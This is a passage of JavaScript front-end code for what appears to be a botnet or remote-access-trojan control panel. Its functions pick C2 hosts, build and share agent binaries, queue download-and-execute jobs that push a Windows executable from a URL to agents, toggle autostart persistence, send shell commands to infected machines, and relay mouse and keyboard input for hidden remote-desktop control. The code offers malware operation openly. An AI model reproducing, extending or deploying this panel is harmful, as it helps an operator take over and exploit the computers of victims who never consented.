    const row = (window._botPool?.agent?.builds || []).find((b) => String(b.tag || '') === tag);
    if (row?.sync_host) return String(row.sync_host);
  }
  const sel = document.getElementById('botBuildHost');
  return String(sel?.value || window._botBuildHostDefault || botC2Hosts()[0] || '');
}

function botHostKey(h) {
  h = String(h || '').trim().toLowerCase();
  if (!h) return '';
  try { return new URL(h.includes('://') ? h : ('http://' + h)).hostname; } catch (_) {}
  return h.split('/')[0].split(':')[0];
}

function botRelayLive(host) {
  const d = window._botDiscovery || {};
  if (d.needs_vps) return false;
  const live = botC2Hosts();
  const key = botHostKey(host);
  if (!key) return !!(d.bridge_host || live.length);
  if (botHostKey(d.bridge_host) === key) return true;
  return live.some((h) => botHostKey(h) === key);
}

function botBuildHostOptions(selected, tag) {
  const hosts = botC2Hosts();
  const cur = String(selected || hosts[0] || '');
  if (!hosts.length) {
    return `<div class="bot-build-menu-hint">${escHtml(t('bots_c2_host_none'))}</div>`;
  }
  return `<div class="bot-build-menu-host">
    <span>${escHtml(t('bots_c2_host'))}</span>
    <div class="bot-host-picks">${botHostPickHtml(hosts, cur, tag || '')}</div>
  </div>`;
}

function botBuildIcons() {
  return {
    gear: `<svg width="13" height="13" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.85" stroke-linecap="round" aria-hidden="true"><path d="M12 15a3 3 0 1 0 0-6 3 3 0 0 0 0 6z"/><path d="M19.4 15a1.65 1.65 0 0 0 .33 1.82l.06.06a2 2 0 0 1-2.83 2.83l-.06-.06a1.65 1.65 0 0 0-1.82-.33 1.65 1.65 0 0 0-1 1.51V21a2 2 0 0 1-4 0v-.09A1.65 1.65 0 0 0 9 19.4a1.65 1.65 0 0 0-1.82.33l-.06.06a2 2 0 0 1-2.83-2.83l.06-.06A1.65 1.65 0 0 0 4.68 15a1.65 1.65 0 0 0-1.51-1H3a2 2 0 0 1 0-4h.09A1.65 1.65 0 0 0 4.6 9a1.65 1.65 0 0 0-.33-1.82l-.06-.06a2 2 0 0 1 2.83-2.83l.06.06A1.65 1.65 0 0 0 9 4.68a1.65 1.65 0 0 0 1-1.51V3a2 2 0 0 1 4 0v.09a1.65 1.65 0 0 0 1 1.51 1.65 1.65 0 0 0 1.82-.33l.06-.06a2 2 0 0 1 2.83 2.83l-.06.06A1.65 1.65 0 0 0 19.4 9a1.65 1.65 0 0 0 1.51 1H21a2 2 0 0 1 0 4h-.09a1.65 1.65 0 0 0-1.51 1z"/></svg>`,
    trash: `<svg width="13" height="13" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.9" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><path d="M3 6h18"/><path d="M8 6V4h8v2"/><path d="M19 6l-1 14H6L5 6"/><path d="M10 11v6"/><path d="M14 11v6"/></svg>`,
    relay: `<svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.85" stroke-linecap="round" aria-hidden="true"><circle cx="12" cy="13" r="2"/><path d="M8.5 9.5a5 5 0 0 1 7 0"/><path d="M5.8 6.8a9 9 0 0 1 12.4 0"/><path d="M12 15v5"/></svg>`,
  };
}

function botBuildRowHtml(b, pending, ptag) {
  const tag = String(b.tag || '');
  const isPend = !!(b.pending || (ptag && tag === ptag));
  const keys = window._botShareKeys || (window._botShareKeys = {});
  const share = b.share || {};
  const url = botShareUrl(share);
  const key = String(share.key_display || share.access_key || '');
  const shown = !!(keys[tag] && keys[tag].shown);
  if (key) keys[tag] = { url, key, shown };
  const size = formatBotAgentSize(b.size || 0);
  const at = String(b.built_at || '').slice(0, 16);
  const bc = botCountForTag(tag);
  const safe = escAttr(tag);
  const host = botBuildHostFor(tag);
  const relayOn = botRelayLive(host || b.sync_host);
  const openShare = String(window._botShareOpen || '');
  const openMenu = String(window._botMenuOpen || '');
  const shareOn = openShare === tag ? ' is-share' : '';
  const menuOn = openMenu === tag ? ' is-menu' : '';
  const ico = botBuildIcons();
  if (isPend) {
    const curPct = pending?.pct || 4;
    return `<div class="bot-build-slot is-pending" data-tag="${safe}" style="--build-pct:${curPct}">
      <div class="bot-build-main">
        <div class="bot-build-slot-name">${escHtml(tag)}</div>
        <div class="bot-build-slot-meta" id="botPendingMeta">${escHtml(pending?.line || t('bots_agent_building'))}</div>
      </div>
    </div>`;
  }
  const hostHtml = botBuildHostOptions(host, tag);
  return `<div class="bot-build-slot${menuOn}${shareOn}" data-tag="${safe}">
    <button type="button" class="bot-build-main" onclick="downloadBotAgent('${safe}')" title="${escAttr(t('bots_agent_download'))}">
      <span class="bot-build-slot-name">${escHtml(tag)}<span class="bot-build-n" title="${escAttr(t('bots_build_count'))}">${bc.n}</span></span>
      <span class="bot-build-slot-meta">${escHtml(size)}</span>
    </button>
    <span class="bot-build-relay${relayOn ? ' is-on' : ''}" title="${escAttr(relayOn ? t('bots_relay_on') : t('bots_relay_off'))}">${ico.relay}</span>
    <div class="bot-build-gear-wrap">
      <button type="button" class="bot-build-gear" onclick="toggleBotBuildMenu(event,'${safe}')" title="${escAttr(t('bots_build_menu'))}">${ico.gear}</button>
      <div class="bot-build-menu">
        ${at ? `<div class="bot-build-menu-hint">${escHtml(t('bots_build_at'))} · ${escHtml(at)}</div>` : ''}
        <button type="button" class="bot-build-menu-btn" onclick="toggleBotBuildShare(event,'${safe}')">${escHtml(t('bots_share_tag'))}</button>
        <button type="button" class="bot-build-menu-btn" onclick="rebuildBotBuild('${safe}')">${escHtml(t('bots_rebuild'))}</button>
        ${hostHtml}
        <button type="button" class="bot-build-menu-btn is-danger" onclick="deleteBotBuild('${safe}')">${ico.trash}<span>${escHtml(t('delete'))}</span></button>
      </div>
      <div class="bot-build-share">
        ${url
          ? `<div class="bot-share-url">${escHtml(url)}</div>
             <div class="stream-stats-key">
               <code class="stream-stats-key-val" id="botShareKey-${safe}">${shown ? escHtml(key) : '••••-••••-••••'}</code>
               <button type="button" class="stream-stats-eye" onclick="toggleBotAgentShareKey('${safe}')" title="${escAttr(shown ? t('bots_share_hide') : t('bots_share_show'))}">
                 <svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round"><path d="M1 12s4-8 11-8 11 8 11 8-4 8-11 8-11-8-11-8z"/><circle cx="12" cy="12" r="3"/></svg>
               </button>
             </div>
             <button type="button" class="copy-btn" onclick="event.stopPropagation();copyBotAgentShare('${safe}')">${escHtml(t('copy'))}</button>
             <button type="button" class="copy-btn" onclick="event.stopPropagation();copyBotAgentShareKey('${safe}')">${escHtml(t('bots_share_copy_key'))}</button>
             <button type="button" class="copy-btn" onclick="event.stopPropagation();mintBotAgentShare('${safe}', true)">${escHtml(t('bots_share_rotate'))}</button>`
          : `<div class="bot-share-hint">${escHtml(t('bots_share_none'))}</div>
             <button type="button" class="copy-btn" onclick="event.stopPropagation();mintBotAgentShare('${safe}', false)">${escHtml(t('bots_share_create'))}</button>`}
      </div>
    </div>
  </div>`;
}

function botBuildMountHtml(html, enter) {
  const wrap = document.createElement('div');
  wrap.innerHTML = html.trim();
  const el = wrap.firstElementChild;
  if (enter && el) {
    el.classList.add('is-enter');
    requestAnimationFrame(() => {
      requestAnimationFrame(() => el.classList.add('is-in'));
    });
    el.addEventListener('transitionend', () => {
      el.classList.remove('is-enter', 'is-in');
    }, { once: true });
  }
  return el;
}

function renderBotBuilds(pool, canUse) {
  const box = document.getElementById('botBuildsBox');
  const list = document.getElementById('botBuildsList');
  const cnt = document.getElementById('botBuildsCount');
  const builds = (pool?.agent?.builds || []).slice();
  const max = +(pool?.agent?.build_slots || 5);
  const pending = window._botPendingBuild;
  const ptag = String(pending?.tag || '').trim();
  if (ptag && !builds.some((b) => String(b.tag || '') === ptag)) {
    builds.unshift({ tag: ptag, pending: true, size: 0, built_at: '', share: {} });
  }
  if (box) box.hidden = false;
  if (cnt) cnt.textContent = `${Math.min(builds.length, max)}/${max}`;
  if (!list) return;
  if (!canUse || !pool?.token || !builds.length) {
    list.innerHTML = '<span class="dash-muted">' + escHtml(t('bots_builds_empty')) + '</span>';
    list.dataset.sig = '';
    return;
  }
  const nextTags = builds.map((b) => String(b.tag || ''));
  const have = [...list.querySelectorAll('.bot-build-slot')];
  const curTags = have.map((el) => el.dataset.tag || '');
  const openShare = String(window._botShareOpen || '');
  const openMenu = String(window._botMenuOpen || '');
  const shareSig = builds.map((b) => String(b.share?.share_id || b.share?.url_path || '')).join(',');
  const countSig = nextTags.map((tg) => String(botCountForTag(tg).n)).join(',');
  const sig = nextTags.join('\0') + '|' + (ptag || '') + '|' + openShare + '|' + openMenu + '|' + shareSig + '|' + countSig;
  const sameOrder = curTags.length === nextTags.length && curTags.every((t, i) => t === nextTags[i]);
  if (sameOrder && list.dataset.sig === sig) {
    const meta = document.getElementById('botPendingMeta');
    if (meta && pending) meta.textContent = pending.line || t('bots_agent_building');
    have.forEach((el, i) => {
      const nEl = el.querySelector('.bot-build-n');
      if (nEl) nEl.textContent = String(botCountForTag(nextTags[i]).n);
    });
    return;
  }
  if (sameOrder && have.length) {
    have.forEach((el, i) => {
      const wasPend = el.classList.contains('is-pending');
      const nowPend = !!(builds[i].pending || (ptag && nextTags[i] === ptag));
      if (wasPend === nowPend && !openShare && !openMenu) {
        const meta = el.querySelector('#botPendingMeta');
        if (meta && pending) meta.textContent = pending.line || t('bots_agent_building');
        return;
      }
      const neu = botBuildMountHtml(botBuildRowHtml(builds[i], pending, ptag), false);
      if (neu) {
        if (wasPend && !nowPend) neu.classList.add('is-ready');
        el.replaceWith(neu);
      }
    });
    list.dataset.sig = sig;
    return;
  }
  const rest = nextTags.filter((t) => t !== ptag);
  const curRest = curTags.filter((t) => t !== ptag);
  const onlyNewPend = ptag && !curTags.includes(ptag) && rest.join('\0') === curRest.join('\0');
  if (onlyNewPend) {
    list.querySelector('.dash-muted')?.remove();
    const row = builds.find((b) => String(b.tag || '') === ptag) || { tag: ptag, pending: true };
    const el = botBuildMountHtml(botBuildRowHtml(row, pending, ptag), true);
    if (el) list.prepend(el);
    list.dataset.sig = sig;
    return;
  }
  list.innerHTML = builds.map((b) => botBuildRowHtml(b, pending, ptag)).join('');
  list.dataset.sig = sig;
}

function toggleBotBuildMenu(ev, tag) {
  ev?.stopPropagation?.();
  closeBotMorphPop();
  window._botMenuOpen = window._botMenuOpen === tag ? '' : tag;
  if (window._botMenuOpen === tag) window._botShareOpen = '';
  renderBotBuilds(window._botPool, window._botsCanUse);
}

function toggleBotBuildShare(ev, tag) {
  ev?.stopPropagation?.();
  window._botShareOpen = window._botShareOpen === tag ? '' : tag;
  window._botMenuOpen = '';
  renderBotBuilds(window._botPool, window._botsCanUse);
}

function rebuildBotBuild(tag) {
  const tagEl = document.getElementById('botBuildTag');
  if (tagEl) {
    tagEl.value = tag;
    tagEl.dataset.dirty = '1';
  }
  const host = botBuildHostFor(tag);
  setBotBuildHost(tag, host);
  fillBotHostSelect(document.getElementById('botBuildHost'), host);
  window._botMenuOpen = '';
  window._botShareOpen = '';
  buildBotAgent(document.getElementById('botAgentBuildBtn'));
}

function deleteBotBuild(tag) {
  const pool = window._botPool;
  if (!pool?.token || !tag) return;
  window._botMenuOpen = '';
  window._botShareOpen = '';
  renderBotBuilds(window._botPool, window._botsCanUse);
  openConfirmModal(
    t('bots_build_delete_title'),
    t('bots_build_delete_confirm', { name: tag }),
    async () => {
      const fd = new FormData();
      fd.append('action', 'bot_agent_build_delete');
      fd.append('token', pool.token);
      fd.append('tag', tag);
      try {
        const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
        const data = await readResJson(res);
        if (data.builds && pool.agent) {
          pool.agent.builds = data.builds;
          pool.agent.build_used = data.builds.length;
        }
        renderBotBuilds(window._botPool, window._botsCanUse);
      } catch (_) {}
    },
    t('delete_confirm')
  );
}

async function mintBotAgentShare(tag, rotate) {
  const pool = window._botPool;
  if (!pool?.token || !tag) return;
  window._botShareOpen = tag;
  try {
    const fd = new FormData();
    fd.append('action', 'bot_agent_share');
    fd.append('token', pool.token);
    fd.append('tag', tag);
    if (rotate) fd.append('rotate', '1');
    if (typeof DASH_CSRF === 'string' && DASH_CSRF) fd.append('csrf', DASH_CSRF);
    const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
    const data = await readResJson(res);
    if (!data.ok) {
      console.warn('[share] server error:', data.error || 'unknown');
      return;
    }
    if (data.builds && pool.agent) pool.agent.builds = data.builds;
    else await loadBots(true);
    const share = data.share || (pool.agent?.builds || []).find((b) => String(b.tag || '') === tag)?.share || {};
    window._botShareOpen = tag;
    window._botShareKeys = window._botShareKeys || {};
    window._botShareKeys[tag] = {
      shown: true,
      url: botShareUrl(share),
      key: String(share.key_display || share.access_key || ''),
    };
    const list = document.getElementById('botBuildsList');
    if (list) list.dataset.sig = '';
    renderBotBuilds(window._botPool, window._botsCanUse);
  } catch (err) {
    console.warn('[share] error:', err);
  }
}

function toggleBotAgentShareKey(tag) {
  const keys = window._botShareKeys || {};
  const row = keys[tag];
  if (!row) return;
  row.shown = !row.shown;
  const el = document.getElementById('botShareKey-' + tag);
  if (el) el.textContent = row.shown ? row.key : '••••-••••-••••';
}

function copyBotAgentShare(tag) {
  const v = (window._botShareKeys || {})[tag]?.url || '';
  if (v) copyText(v);
}

function copyBotAgentShareKey(tag) {
  const v = (window._botShareKeys || {})[tag]?.key || '';
  if (v) copyText(v);
}

async function saveBotNote(id, input) {
  const aid = String(id || '');
  if (!aid) return;
  const note = String(input?.value || '').slice(0, 240);
  const row = (window._lastAgents || []).find((x) => String(x.id) === aid);
  if (row && String(row.note || '') === note) return;
  const fd = new FormData();
  fd.append('action', 'bot_agent_note');
  fd.append('agent', aid);
  fd.append('note', note);
  try {
    const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
    const data = await res.json();
    if (data.ok && row) row.note = note;
  } catch (_) {}
}

async function toggleBotFlag(id) {
  const aid = String(id || '');
  const row = (window._lastAgents || []).find((x) => String(x.id) === aid);
  if (!aid || !row) return;
  const next = String(row.flag || '') === 'file' ? '' : 'file';
  row.flag = next;
  renderBotAgents(window._lastAgents || [], window._botsCanUse);
  const fd = new FormData();
  fd.append('action', 'bot_agent_note');
  fd.append('agent', aid);
  fd.append('note', String(row.note || ''));
  fd.append('flag', next);
  try {
    await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
  } catch (_) {}
}

async function runBotDex() {
  const inp = document.getElementById('botDexUrl');
  const msg = document.getElementById('botDexMsg');
  const btn = document.getElementById('botDexBtn');
  const url = (inp?.value || '').trim();
  if (msg) { msg.textContent = ''; msg.className = 'bot-dex-msg'; }
  if (!url) {
    if (msg) { msg.textContent = t('bots_dex_bad_url'); msg.classList.add('err'); }
    return;
  }
  if (btn) btn.disabled = true;
  const fd = new FormData();
  fd.append('action', 'bot_dex');
  fd.append('url', url);
  fd.append('mode', document.getElementById('botDexMap')?.checked ? 'map' : 'run');
  const tag = String(window._botBuildFilter || '');
  if (tag) fd.append('tag', tag);
  try {
    const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
    const data = await res.json();
    if (!data.ok) {
      const err = data.error === 'no_bot_sub' ? t('bots_err_sub')
        : data.error === 'pool_off' ? t('bots_err_off')
        : data.error === 'no_agents' ? t('bots_dex_none')
        : data.error === 'bad_url' ? t('bots_dex_bad_url')
        : data.error === 'html' ? t('bots_dex_err_html')
        : data.error === 'not_pe' ? t('bots_dex_err_not_pe')
        : (data.error || t('error'));
      if (msg) { msg.textContent = err; msg.classList.add('err'); }
      else alert(err);
      return;
    }
    const map = document.getElementById('botDexMap')?.checked !== false;
    if (msg) {
      msg.textContent = t(map ? 'bots_dex_queued_map' : 'bots_dex_queued_run', { n: data.queued || 0 });
      msg.classList.add('ok');
    }
    const live = document.getElementById('botDexLive');
    if (live) {
      live.textContent = t('bots_dex_live_wait');
      live.className = 'bot-dex-live';
    }
    loadBots(true);
  } catch (e) {
    if (msg) { msg.textContent = t('error') + ': ' + (e.message || 'network'); msg.classList.add('err'); }
    else alert(t('error') + ': ' + (e.message || 'network'));
  } finally {
    if (btn) btn.disabled = !window._botsCanUse;
  }
}

async function runBotAutostart(off, agentId) {
  const msg = document.getElementById('botAsMsg');
  const onBtn = document.getElementById('botAsOnBtn');
  const offBtn = document.getElementById('botAsOffBtn');
  if (msg) { msg.textContent = ''; msg.className = 'bot-dex-msg'; }
  if (onBtn) onBtn.disabled = true;
  if (offBtn) offBtn.disabled = true;
  const fd = new FormData();
  fd.append('action', 'bot_autostart');
  if (off) fd.append('off', '1');
  if (agentId) fd.append('agent', agentId);
  try {
    const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
    const data = await res.json();
    if (!data.ok) {
      const err = data.error === 'no_bot_sub' ? t('bots_err_sub')
        : data.error === 'pool_off' ? t('bots_err_off')
        : data.error === 'no_agents' ? t('bots_dex_none')
        : (data.error || t('error'));
      if (msg) { msg.textContent = err; msg.classList.add('err'); }
      else alert(err);
      return;
    }
    const key = off ? 'bots_as_ok_off' : 'bots_as_ok';
    if (msg) { msg.textContent = t(key, { n: data.updated ?? data.queued ?? 0 }); msg.classList.add('ok'); }
    loadBots(true);
  } catch (e) {
    if (msg) { msg.textContent = t('error') + ': ' + (e.message || 'network'); msg.classList.add('err'); }
    else alert(t('error') + ': ' + (e.message || 'network'));
  } finally {
    const can = !!window._botsCanUse;
    if (onBtn) onBtn.disabled = !can;
    if (offBtn) offBtn.disabled = !can;
  }
}

async function sendBotConsole(ev) {
  if (ev) ev.preventDefault();
  const inp = document.getElementById('botTermInput');
  const cmd = (inp?.value || '').trim();
  if (!cmd) return;
  const aid = window._botAgentId;
  if (!aid) return;
  inp.value = '';
  const fd = new FormData();
  fd.append('action', 'bot_exec');
  fd.append('agent', aid);
  fd.append('command', cmd);
  try {
    const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
    const data = await res.json();
    if (!data.ok) {
      alert(data.error === 'no_bot_sub' ? t('bots_err_sub')
        : data.error === 'pool_off' ? t('bots_err_off')
        : data.error === 'empty_command' ? t('bots_err_empty')
        : (data.error || t('error')));
      return;
    }
    loadBots(true);
  } catch (e) {
    alert(t('error') + ': ' + (e.message || 'network'));
  }
}

(function bindBotRemoteUi() {
  bindBotFsUi();
  const stage = document.getElementById('botRdStage');
  if (!stage) return;
  stage.addEventListener('mousemove', (ev) => {
    if (!window._botRdOn) return;
    const now = Date.now();
    if (now - _botRdMoveAt < 20) return;
    _botRdMoveAt = now;
    const pt = mapBotRdClick(ev);
    if (pt) botRdSend(`m,${pt.x},${pt.y}`);
  });
  stage.addEventListener('mousedown', (ev) => {
    if (!window._botRdOn) return;
    ev.preventDefault();
    stage.focus();
    const pt = mapBotRdClick(ev);
    if (!pt) return;
    const b = ev.button === 2 ? 2 : (ev.button === 1 ? 3 : 1);
    botRdSend(`c,${pt.x},${pt.y},${b},1`);
  });
  stage.addEventListener('mouseup', (ev) => {
    if (!window._botRdOn) return;
    ev.preventDefault();
    const pt = mapBotRdClick(ev);
    if (!pt) return;
    const b = ev.button === 2 ? 2 : (ev.button === 1 ? 3 : 1);
    botRdSend(`c,${pt.x},${pt.y},${b},0`);
  });
  stage.addEventListener('wheel', (ev) => {
    if (!window._botRdOn) return;
    ev.preventDefault();
    const d = Math.max(-360, Math.min(360, Math.round(-ev.deltaY)));
    botRdSend(`w,${d}`);
  }, { passive: false });
  stage.addEventListener('contextmenu', (ev) => ev.preventDefault());
  stage.addEventListener('keydown', (ev) => {
    if (!window._botRdOn) return;
    if (ev.key === 'Tab' || ev.key.startsWith('F') || ev.ctrlKey || ev.altKey || ev.metaKey) {
      ev.preventDefault();
    }
    const vk = botRdKeyVk(ev);
    if (!vk) return;
    botRdSend(`k,${vk},1`);
  });
  stage.addEventListener('keyup', (ev) => {
    if (!window._botRdOn) return;
    const vk = botRdKeyVk(ev);
    if (!vk) return;
    botRdSend(`k,${vk},0`);
  });
  document.addEventListener('fullscreenchange', () => {
    if (!window._botRdOn) return;
    botRdWatch(botRdQuality());
  });
})();

function deleteBotAgent(id, name) {
  openConfirmModal(
    t('bots_delete_title'),
    t('bots_delete_confirm', { name: name || id }),
    async () => {
      const fd = new FormData();
      fd.append('action', 'bot_agent_delete');
      fd.append('agent', id);
      const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
      const data = await res.json();
      if (data.ok) {
        if (window._botAgentId === id) {
          window._botAgentId = '';
          setBotTermIdle();
        }
        loadBots();
      } else alert(data.error || t('error'));
    },
    t('delete_confirm')
  );
}
